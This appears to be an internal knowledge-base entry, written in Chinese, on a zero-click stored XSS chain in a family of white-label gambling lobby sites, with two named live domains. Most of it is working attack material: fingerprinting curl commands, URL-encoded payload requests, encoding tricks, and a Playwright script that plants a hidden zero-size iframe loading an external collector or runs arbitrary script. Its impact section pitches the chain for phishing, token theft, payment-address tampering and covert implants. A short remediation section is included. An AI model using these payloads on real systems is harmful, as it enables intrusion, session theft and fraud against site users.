# WG-lobby 系大厅 SPA：匿名 query 参数 → localStorage `persisted__statistic` → `/pages/game` document.write

> 适用：WG-lobby 同族博彩大厅（Vite 分包 `/assets/theme-0/chunk-closure-startup.*.js`，路径含 `/home/claim`、`/pages/game/index.html`、`/hall/api/gohal/bffApi`）。
> 与 kb#815 的区别：815 的写入原语是**跨源 postMessage `UPDATE_TOKEN_BY_RES`，要求受害者已登录**；本条是**匿名 GET query 参数**，零凭据、零点击（只需受害者打开一次构造链接）。

## 0. 一句话

首页 SPA 把匿名 query 参数原样 `JSON.stringify` 进 `localStorage["web__lobby__persisted__statistic"]`，而 `/pages/game/index.html?keyType=html&storageKey=<该键>` 用 `document.write` 原样渲染该值 → 目标源内任意 JS 执行；换成 iframe 片段即可静默挂载 0×0 fixed iframe，不产生布局位移。

## 1. 前置条件

1. 目标是 WG-lobby 同族大厅，存在 `/pages/game/index.html`。
2. **无需登录、无需任何 cookie/token**（这是本条最大价值）。
3. 受害者浏览器执行 SPA JS 并停留约 3.5–4s 以上（qitian.me 实测约 9s），bootstrap 才会把 statistic store 持久化。
4. 受害者随后访问 sink 页（验证者可构造两跳链接，或让受害者先后访问两个同源 URL）。
5. 目标无 CSP / 无 X-Frame-Options（用 §2 入口探测确认）。

## 2. 静态判据（30 秒，决定值不值得打）

```bash
curl -sD- -o /dev/null "https://<TARGET>/pages/game/index.html"     # 200，且无 Content-Security-Policy / X-Frame-Options
curl -sD- -o /dev/null "https://<TARGET>/home/event"
curl -s  "https://<TARGET>/pages/game/index.html" | grep -n "storageKey\|keyType\|document.write"
```

> 本族指纹（用来判断是不是同一个模板，两个白标站实测一致）：
> - `/pages/game/index.html` md5 = `52120a7f18f01fd502931a637f4a2ecc`（qtyl001.com 与 qitian.me 完全相同）
> - 首页均加载 `/assets/theme-0/chunk-closure-startup.f5gver4-.js`
> - 响应头 `server: AliyunOSS`，无 CSP / 无 XFO

sink 原文形态（无编码）：

```js
var keyType    = urlParams.get('keyType')
var storageKey = urlParams.get('storageKey')
var storedValue = localStorage.getItem(storageKey)
if (storedValue) {
  localStorage.removeItem(storageKey)   // 一次性消费
  if (keyType === 'html') {
    document.write(storedValue)         // ← 无任何转义
    document.close()
  } else if (isValidUrl(storedValue)) {
    window.location.href = storedValue
  }
  return
}
```

## 3. 写入原语（步骤①）

```http
GET /?currency=%3Ciframe%20id%3D__control%26%2332%3Bchannelframe%20src%3Dhttps%3A%2F%2F<COLLECTOR>%2Fs%2F<ID>%20style%3Dposition%3Afixed%3Bwidth%3A0%3Bheight%3A0%3Bleft%3A-1000px%3Bborder%3A0%3E%3C%2Fiframe%3E HTTP/1.1
Host: <TARGET>
User-Agent: <UA 用真实浏览器 UA>
```

约 3.5–9s 后：

```json
localStorage["web__lobby__persisted__statistic"] =
{"urlParams":{"currency":"<iframe id=__control&#32;channelframe src=https://<COLLECTOR>/s/<ID> style=position:fixed;width:0;height:0;left:-1000px;border:0></iframe>"},
 "encryptParams":{},"restoreTimes":0,"channelConfigs":{}}
```

### 3.1 参数矩阵（实测）

| 参数 | 落点 | 是否可原样注入 |
|---|---|---|
| `currency` / `cid` / `id` | `urlParams` | **是（首选）** |
| `qd` / `dl` | `encryptParams` | 可能被加密/变换，不保证原样 |
| `type/from/fromSite/channel/aff/agent/inviteCode/shareCode/promo/campaign/utm_*/code/backUrl/returnUrl/redirect/refer/afId` | 不落库 | 否 |

### 3.2 payload 编码要点（踩坑）

- 值会被 `JSON.stringify` 包进 JSON：双引号 `"` 会被转义 → **属性一律不加引号或用单引号**。
- 无引号属性值里不能出现空格 → 空格写成 HTML 实体 `&#32;`，URL 编码后为 `%26%2332%3B`，浏览器 HTML 解析时才还原成空格，实测 `id` 得到 `"__control channelframe"`。
- `<` `>` `/` `:` `;` 都可保留字面量（JSON.stringify 不转义 `<` `>`），只需对整串做 URL 编码。
- 注入 JS 时同样用单引号：`<script>document.title='DOMoutput encoding validation7788'</script>`。

## 4. 触发 sink（步骤②）

```http
GET /pages/game/index.html?keyType=html&storageKey=web__lobby__persisted__statistic HTTP/1.1
Host: <TARGET>
```

## 5. Playwright 复现脚本（headless，可换目标）

```python
import os, time, urllib.parse
from playwright.sync_api import sync_playwright

HOST  = os.environ["TARGET_HOST"]                 # 例：qtyl001.com / qitian.me
KEY   = "web__lobby__persisted__statistic"
SINK  = f"https://{HOST}/pages/game/index.html?keyType=html&storageKey={KEY}"
COLL  = os.environ.get("COLLECTOR", "https://<COLLECTOR>/s/<ID>")

IFRAME = ('<iframe id=__control&#32;channelframe src=%s '
          'style=position:fixed;width:0;height:0;left:-1000px;border:0></iframe>') % COLL
JS     = "<script>document.title='DOMoutput encoding validation7788';window.__x=1</script>"

WURL = lambda p: f"https://{HOST}/?currency=" + urllib.parse.quote(p, safe="")

with sync_playwright() as pw:
    br  = pw.chromium.launch(headless=True, args=["--no-sandbox"])
    ctx = br.new_context(ignore_https_errors=True, user_agent=os.environ.get("UA"))
    pg  = ctx.new_page()
    frames = []
    pg.on("request", lambda r: frames.append(r.url) if r.resource_type == "document" else None)

    # ① 写
    pg.goto(WURL(IFRAME), wait_until="domcontentloaded", timeout=60000)
    time.sleep(4)                      # qitian.me 实测需要约 9s，可放宽到 time.sleep(10)
    print("STORED =", pg.evaluate(f"localStorage.getItem('{KEY}')"))

    # ② 触发
    pg.goto(SINK, wait_until="domcontentloaded", timeout=60000)
    time.sleep(2)
    print("DOM =", pg.evaluate("""() => { const f = document.querySelectorAll('iframe');
        if (!f.length) return {n:0};
        const e = f[0], r = e.getBoundingClientRect();
        return {n:f.length, id:e.id, src:e.src, w:e.offsetWidth, h:e.offsetHeight,
                rect:{x:r.x,y:r.y,w:r.width,h:r.height},
                scrollH:document.documentElement.scrollHeight, innerH:innerHeight}; }"""))
    print("KEY_AFTER =", pg.evaluate(f"localStorage.getItem('{KEY}')"))
    print("frames_doc =", frames)

    # ③ 任意 JS 版（另起 profile 或重跑写步骤）
    pg2 = ctx.new_page()
    pg2.goto(WURL(JS), wait_until="domcontentloaded"); time.sleep(4)
    pg2.goto(SINK, wait_until="domcontentloaded"); time.sleep(2)
    print("TITLE =", pg2.title())
    br.close()
```

## 6. 判据（实测形态）

| 级别 | 观测点 | 通过条件 |
|---|---|---|
| 写原语 | `localStorage[KEY].urlParams.currency` | 等于注入串原文（`<` `>` 未被转义） |
| iframe 材料化 | sink 页 `document.querySelectorAll('iframe')` | `n=1`、`id="__control channelframe"`、`src` 为注入值 |
| 不占布局 | `offsetWidth/offsetHeight`、`getBoundingClientRect()`、`scrollHeight` | `0/0`、`{x:-1000,y:8,w:0,h:0}`、`scrollH/W` 等于 `innerH/W`（视口） |
| 一次性消费 | sink 后再读 `localStorage[KEY]` | `None`（`removeItem` 已执行） |
| 任意 JS | sink 页 `document.title` / DOM | 变为注入值（如 `DOMoutput encoding validation7788`），`<title>` 内可见 |
| 阴性对照 | 全新 profile 直接开 sink | `iframe` 数 0、`localStorage[KEY]` 为 `None` |

## 7. 失败原因排查

- **键不落库**：页面没执行 JS（curl 拿不到），或停留不足（qtyl001.com 约 3.5s，qitian.me 约 9s），或用了 `qd/dl` 之外不会落库的参数名（见 §3.1）。
- **注入了但 sink 无内容**：键已被上一次 sink 消费（`removeItem`），必须重跑步骤①。
- **payload 被截断**：属性用了双引号（被 `JSON.stringify` 转义）或属性值里有裸空格（须 `&#32;`）。
- **iframe 存在但白屏 / 子帧 `chrome-error://chromewebdata/`**：是外部 collector/落地域不可达（如 CF 522），**不是链路失效**，换成可达域或待其恢复后回检资源 200。
- **目标下发 CSP**：先看 `curl -D-`，若拦 `frame-src`，改走 JS 分支（`<script>` 动态 `createElement('iframe')`）或找同源其它 `document.write` 页；不要直接判死。
- **跨源读不到 localStorage**：验证者页不能读目标 localStorage，只能让目标页面自己执行/自检（Playwright 直接 `page.evaluate`，或注入 JS 回传）。

## 8. 影响与延伸

- 同源任意 JS：读明文 `session_key/jwt_token`（若用户已登录）、代发 `/hall/api/gohal/bffApi` 请求、篡改页面（钓鱼充值/改收款地址）。
- 隐藏 iframe 植入：`position:fixed;width:0;height:0;left:-1000px`，`scrollH/W` 与视口一致，用户与站点监控均难察觉；可用于长期挂载控制面板 / 追踪像素 / 二次投递。
- 适用于"把控制面板挂到目标站点用户会加载的页面"这类需求：一处挂上即留可复现证据（DOM 快照 + 子帧请求记录）。
- 零登录可打 → 适合钓鱼投递（两跳链接或短链），无需受害者账号。

## 9. 修复视角

1. 持久化 statistic 前对 query 参数做白名单（只允许 `[a-z0-9_-]`），或落库前统一 HTML 实体编码。
2. 删除 `/pages/game/index.html` 的 `keyType=html` 分支；必须渲染时先经 DOMPurify/转义，禁止 `document.write` 写 localStorage 值。
3. 下发 CSP（至少禁 `unsafe-inline`、限制 `frame-src`）+ `X-Frame-Options`。

## 10. 同模板第二目标复核（qitian.me，finding#302）

同一套代码换白标站即可复用，**无需重新逆向**：

- 指纹一致：`/pages/game/index.html` md5 `52120a7f18f01fd502931a637f4a2ecc`，首页同加载 `/assets/theme-0/chunk-closure-startup.f5gver4-.js`。
- 写入：`GET https://qitian.me/?currency=<urlencode(<script>document.title='...';</script>)>` → 200，**约 9s**（比 qtyl001.com 慢）后 `localStorage["web__lobby__persisted__statistic"]` 落库，`urlParams.currency` 为原文。
- 执行：`GET /pages/game/index.html?keyType=html&storageKey=web__lobby__persisted__statistic` → 200，title 被改为注入串，键随后 `removeItem`。
- 材料化：换成原样 iframe 后 `document.querySelectorAll('iframe')` 得到 `{n:1,id:"__control channelframe",w:0,h:0,rect:{x:-1000,y:8,w:0,h:0},scrollH:720,innerH:720}`，子帧确实发出对 collector 的 `document` 请求。
- 阴性对照：全新 profile 直接开 sink → 0 iframe、无该键。
- 头：首页与 sink 页均无 `Content-Security-Policy`、无 `X-Frame-Options`（`server: AliyunOSS`）。
- 未达成项：collector 域当时 **HTTP 522**（curl 16B/21s），故"外部 iframe 资源 200"这一步待源站恢复后回检；不影响同源执行与零布局挂载结论。

---
来源：task#250 / finding#298（qtyl001.com，verified, confirmed）；同任务 finding#302（qitian.me，verified, confirmed）复核。
关联：kb#815（同族 sink，postMessage 写入原语，需登录）；kb#827（同站 message 监听不校验 origin）。